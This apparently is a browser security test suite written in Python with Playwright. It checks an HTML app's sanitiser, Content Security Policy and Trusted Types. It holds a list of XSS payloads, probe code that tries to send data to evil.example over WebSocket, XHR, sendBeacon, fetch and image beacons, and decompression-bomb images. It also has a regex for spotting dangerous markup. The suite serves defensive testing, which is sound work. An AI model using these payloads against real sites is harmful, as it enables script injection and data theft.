"""Browser-level adversarial suite (Chromium). Run: python3 tests/browser/adversarial_browser.py
Attacks the REAL artifact under its REAL CSP + Trusted Types. Exit code 1 if any check fails."""
import sys, os, struct, zlib, json
from playwright.sync_api import sync_playwright
ART = 'file://' + os.path.abspath(os.path.join(os.path.dirname(__file__), '..', '..', 'caspier-v12-standalone.html'))
res = []
def check(name, ok, info=''):
    res.append(ok); print(('PASS ' if ok else 'FAIL ') + name + (('  -> ' + str(info)[:160]) if (info and not ok) else ''))
def png(w, h):
    raw = b'\x89PNG\r\n\x1a\n'
    def ch(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)
    return raw + ch(b'IHDR', struct.pack('>IIBBBBB', w, h, 8, 2, 0, 0, 0)) + ch(b'IDAT', zlib.compress(b'\x00' * 30)) + ch(b'IEND', b'')
def jpeg(w, h):
    return bytes([0xFF, 0xD8, 0xFF, 0xE0, 0, 4, 0, 0, 0xFF, 0xC0, 0, 17, 8, h >> 8, h & 255, w >> 8, w & 255, 3, 1, 0x22, 0, 2, 0x11, 1, 3, 0x11, 1]) + b'\x00' * 2000
PAY = ['<img src=x onerror="window.__x=1">', '"><svg/onload=window.__x=2>', '</div><script>window.__x=3</script>', '<a href="javascript:window.__x=4">k</a>',
       '`><img src=x onerror=window.__x=5>', '<div><p><b>x</div></p>', '&lt;img src=x onerror=window.__x=6&gt;', '<iframe srcdoc="<script>parent.__x=7</script>"></iframe>',
       '<object data="javascript:window.__x=8"></object>', '<form action="javascript:window.__x=9"><button>x</button></form>', '<math><mtext><style><img src=x onerror=window.__x=10>',
       '<svg><use href="data:image/svg+xml,<svg id=a onload=window.__x=11 xmlns=http://www.w3.org/2000/svg />#a"/></svg>', '<base href="https://evil.example/">', '<meta http-equiv=refresh content="0;url=https://evil.example">',
       '<link rel=stylesheet href="https://evil.example/x.css">', '<style>@import url(https://evil.example/x.css)</style>', '<b style="background:url(https://evil.example/p)">s</b>',
       '\u202e<img src=x onerror=window.__x=12>', '<ｉmg src=x onerror=window.__x=13>', '<img src=x onerror=window.__x=14 \u0000>', '<input onfocus=window.__x=15 autofocus>', '<details open ontoggle=window.__x=16>']
import re as _re
def re_found(h):
    return bool(_re.search(r'<script|<iframe|<object|<embed|<link|<meta|<base|<form|<style|\son[a-z]+=|javascript:|srcdoc|url\s*\(', h, _re.I))

import hashlib, base64, re as _re2
def csp_harness():
    html = open(ART[len('file://'):], encoding='utf8').read()
    probe = """(function(){var R={},V=[];document.addEventListener('securitypolicyviolation',function(e){V.push(e.violatedDirective+'|'+(e.blockedURI||'').slice(0,40))});
    function t(k,f){try{R[k]=f()}catch(e){R[k]='blocked:'+e.name}}
    t('eval',function(){return eval('1+1')});t('indirect',function(){return (0,eval)('1+1')});t('Function',function(){return new Function('return 1')()});
    t('ctor',function(){return (function(){}).constructor('return 1')()});t('timeout',function(){setTimeout('window.__s=1',0);return 'queued'});
    t('wasm',function(){return typeof WebAssembly.compile});
    t('ws',function(){var w=new WebSocket('wss://evil.example/x');return 'created'});
    t('xhr',function(){var x=new XMLHttpRequest();x.open('GET','https://evil.example/x');x.send();return 'sent'});
    t('beacon',function(){return navigator.sendBeacon('https://evil.example/b','x')});
    t('img',function(){var i=new Image();i.src='https://evil.example/p.png';return 'set'});
    t('css',function(){var l=document.createElement('link');l.rel='stylesheet';l.href='https://evil.example/x.css';document.head.appendChild(l);return 'set'});
    t('font',function(){return new FontFace('x','url(https://evil.example/f.woff2)').load().catch(function(){}) && 'loading'});
    t('es',function(){new EventSource('https://evil.example/e');return 'created'});
    t('fetch',function(){fetch('https://evil.example/f').catch(function(){});return 'fetching'});
    t('wiki-allowed',function(){fetch('https://en.wikipedia.org/w/api.php?origin=*').catch(function(){});return 'allowed-origin'});
    setTimeout(function(){window.__csp={R:R,V:V}},800)})();"""
    h = base64.b64encode(hashlib.sha256(probe.encode()).digest()).decode()
    html = _re2.sub(r"(script-src )", lambda m: m.group(1) + "'sha256-%s' " % h, html, count=1)
    html = html.replace('</body>', '<script>' + probe + '</script></body>', 1)
    path = '/tmp/caspier-csp-harness.html'; open(path, 'w', encoding='utf8').write(html); return 'file://' + path

with sync_playwright() as p:
    b = p.chromium.launch(); ctx = b.new_context(viewport={'width': 1280, 'height': 800}); pg = ctx.new_page(); logs = []
    pg.on('console', lambda m: logs.append(m.text))
    pg.goto(ART); pg.wait_for_timeout(1200); pg.evaluate("finishOnboarding()"); pg.wait_for_timeout(600)
    # ---- 1. every sink neutralises every payload
    bad = []
    for i, pl in enumerate(PAY):
        r = pg.evaluate("""(pl)=>{window.__x=0;const out=[];const mk=()=>{const d=document.createElement('div');document.body.appendChild(d);return d};
          let d=mk();d.innerHTML=pl;out.push(d.innerHTML);
          d=mk();d.insertAdjacentHTML('beforeend',pl);out.push(d.innerHTML);
          d=mk();const c=document.createElement('span');d.appendChild(c);c.outerHTML=pl;out.push(d.innerHTML);
          d=mk();const sh=d.attachShadow({mode:'open'});sh.innerHTML=pl;out.push(sh.innerHTML);
          const t=document.createElement('table');t.innerHTML='<tbody>'+pl+'</tbody>';out.push(t.innerHTML);
          const danger=n=>{let bad=0;const walk=e=>{const nm=e.localName;if(/^(script|iframe|object|embed|link|meta|base|form|style|frame|applet)$/.test(nm))bad++;
            for(const a of e.attributes){if(/^on/i.test(a.name)||/javascript:|srcdoc|url\s*\(/i.test(a.value)||a.name==='srcdoc')bad++}
            [...e.children].forEach(walk)};walk(n);if(n.shadowRoot)[...n.shadowRoot.children].forEach(walk);return bad};
          let total=0;document.querySelectorAll('body>div,body>table').forEach(e=>{if(!e.id&&!e.className){total+=danger(e);e.remove()}});
          return [window.__x,out.join('||'),total]}""", pl)
        if r[0] != 0 or r[2] != 0: bad.append((i, r[0], r[2], r[1][:120]))
    check('XSS: %d payloads x 5 sinks (innerHTML, insertAdjacentHTML, outerHTML, ShadowRoot, table ctx) neutralised' % len(PAY), not bad, bad[:2])
    pg.wait_for_timeout(500); check('XSS: no payload executed asynchronously', pg.evaluate("window.__x") == 0)
    # ---- 2. platform controls: CSP + Trusted Types
    c = pg.evaluate("""async()=>{const r={};
      try{new DOMParser().parseFromString('<b>x</b>','text/html');r.dp='ran'}catch(e){r.dp=e.name}
      try{const s=document.createElement('script');s.textContent='window.__y=2';document.body.appendChild(s);r.sc='inserted'}catch(e){r.sc=e.name}
      try{document.write('x');r.dw='ran'}catch(e){r.dw='threw'}
      try{const w=new Worker('data:text/javascript,1');r.wk='created'}catch(e){r.wk='blocked'}
      try{const el=document.createElement('button');el.setAttribute('onclick','window.__y=3');document.body.appendChild(el);el.click();el.remove();r.attr='set'}catch(e){r.attr='blocked-by-TT'}
      const el2=document.createElement('button');el2.setAttribute('data-on-click','alert(1)');document.body.appendChild(el2);el2.click();el2.remove();
      await new Promise(r=>setTimeout(r,300));r.y=window.__y||0;return r}""")
    check('Trusted Types: native DOMParser sink rejects raw strings', c['dp'] == 'TypeError', c)
    check('Trusted Types: dynamic <script> insertion blocked', c['sc'] != 'inserted' and c['y'] == 0, c)
    check('document.write disabled', c['dw'] == 'threw', c)
    check('worker-src none: Worker creation blocked', c['wk'] == 'blocked', c)
    check('inline onclick attribute: blocked by Trusted Types (or never executes); unlisted data-on-click rejected by the action bus', c['y'] == 0 and c['attr'] in ('blocked-by-TT','set') and any('rejected handler' in l for l in logs), c)
    # ---- 2b. REAL page-originated script under the real CSP (CDP evaluate() bypasses eval checks, so use a hashed probe script)
    hp = ctx.new_page(); hp.goto(csp_harness()); hp.wait_for_timeout(2500); H = hp.evaluate('()=>window.__csp'); R, V = H['R'], H['V']
    check('CSP (page script): eval / indirect eval / new Function / Function-constructor blocked', all(str(R[k]).startswith('blocked:EvalError') for k in ('eval', 'indirect', 'Function', 'ctor')), R)
    check('CSP + Trusted Types (page script): string setTimeout blocked and reported', any(v.startswith(('script-src', 'require-trusted-types-for')) for v in V) and hp.evaluate('()=>window.__s') is None, V)
    check('CSP (page script): WebSocket / XHR / sendBeacon / EventSource / fetch to unlisted origins produce connect-src violations',
          sum(1 for v in V if v.startswith('connect-src') and 'evil.example' in v) >= 4, V)
    check('CSP (page script): remote image beacon, remote stylesheet and remote font blocked', any(v.startswith('img-src') for v in V) and any(v.startswith('style-src') for v in V) and any(v.startswith('font-src') for v in V), V)
    check('CSP (page script): the intended Wikipedia origin is NOT blocked', not any('wikipedia' in v for v in V), V)
    hp.close()
    # ---- 3. user-controlled text fields
    pg.evaluate("window.__x=0"); XSS = '<img src=x onerror="window.__x=21"><script>window.__x=22</script>'
    pg.evaluate("goto('profile')"); pg.wait_for_timeout(600)
    pg.fill('#profileBio', XSS); pg.dispatch_event('#profileBio', 'change'); pg.wait_for_timeout(300)
    pg.evaluate("Agent.run('اسمم رو ' + %s + ' بذار')" % json.dumps('<b onmouseover=window.__x=23>x</b>')); pg.wait_for_timeout(500)
    pg.evaluate("Agent.run(%s)" % json.dumps('یادداشت کن: ' + XSS)); pg.wait_for_timeout(500)
    pg.fill('#homeComposerInput', XSS) if pg.evaluate("goto('home'),true") else None; pg.press('#homeComposerInput', 'Enter'); pg.wait_for_timeout(1500)
    pg.reload(); pg.wait_for_timeout(1500); pg.evaluate("goto('profile')"); pg.wait_for_timeout(600)
    dang = pg.evaluate("""()=>{let n=0;document.querySelectorAll('*').forEach(e=>{if(/^(iframe|object|embed)$/.test(e.localName)||(e.localName==='script'&&/__x\s*=/.test(e.textContent)))n++;for(const a of e.attributes){if(/^on/i.test(a.name))n++}});return n}""")
    check('user text fields: payloads render inert (no executable markup in the DOM) before and after reload', (pg.evaluate("window.__x") or 0) == 0 and dang == 0, dang)
    # ---- 4. avatar resource attacks
    def attempt(name, data, mime='image/png'):
        path = '/tmp/atk_' + name; open(path, 'wb').write(data)
        pg.evaluate("goto('profile')"); pg.wait_for_timeout(300)
        pg.set_input_files('#avatarFile', {'name': name + '.png', 'mimeType': mime, 'buffer': data}); pg.wait_for_timeout(800)
        return pg.evaluate("!!document.querySelector('.ac-overlay')")
    check('avatar: 60000x60000 PNG pixel-bomb rejected before decode', not attempt('bomb', png(60000, 60000)))
    check('avatar: extreme compression ratio (12000x12000, 2 KB) rejected', not attempt('ratio', png(12000, 12000)))
    check('avatar: corrupt/garbage header rejected', not attempt('garbage', b'\x00' * 3000))
    check('avatar: truncated JPEG header rejected', not attempt('trunc', b'\xff\xd8\xff' + b'\x00' * 200, 'image/jpeg'))
    check('avatar: non-image MIME rejected', not attempt('html', b'<script>1</script>' * 20, 'text/html'))
    check('avatar: oversize file (>6 MB) rejected', not attempt('big', png(100, 100) + b'0' * (6 * 1024 * 1024 + 10)))
    valid_jpeg = open(os.path.join(os.path.dirname(__file__), 'fixtures', 'avatar-valid.jpg'), 'rb').read()
    ok = []
    for i in range(6):
        ok.append(attempt('ok%d' % i, valid_jpeg, 'image/jpeg')); pg.keyboard.press('Escape'); pg.wait_for_timeout(200)
    check('avatar: repeated select/cancel cycles open the cropper every time and leave no overlay behind', all(ok) and pg.evaluate("document.querySelectorAll('.ac-overlay').length") == 0, ok)
    # ---- 5. concurrency: two tabs writing the same keys
    p2 = ctx.new_page(); p2.goto(ART); p2.wait_for_timeout(1200)
    r = pg.evaluate("CaspierStore.save('quick-notes',[{text:'A',at:1}])"); r2 = p2.evaluate("CaspierStore.save('quick-notes',[{text:'B',at:2}])")
    check('storage: concurrent tab write is detected (conflict) instead of silently overwriting', r['ok'] and (not r2['ok']) and r2.get('conflict'), (r, r2))
    # ---- 6. persistence + security properties survive reload
    pg.evaluate("Settings.set('theme','dark')"); pg.reload(); pg.wait_for_timeout(1200)
    check('security properties survive reload (guard active, theme persisted)', pg.evaluate("Settings.get('theme')") == 'dark' and pg.evaluate("typeof KGuard") == 'object')
    leaks = [l for l in logs if 'Content Security Policy' in l and 'Refused to execute inline' in l]
    check('no inline-script CSP violations from the app itself during the whole run', not leaks, leaks[:2])
    b.close()
print('\n%d/%d checks passed' % (sum(res), len(res))); sys.exit(0 if all(res) else 1)
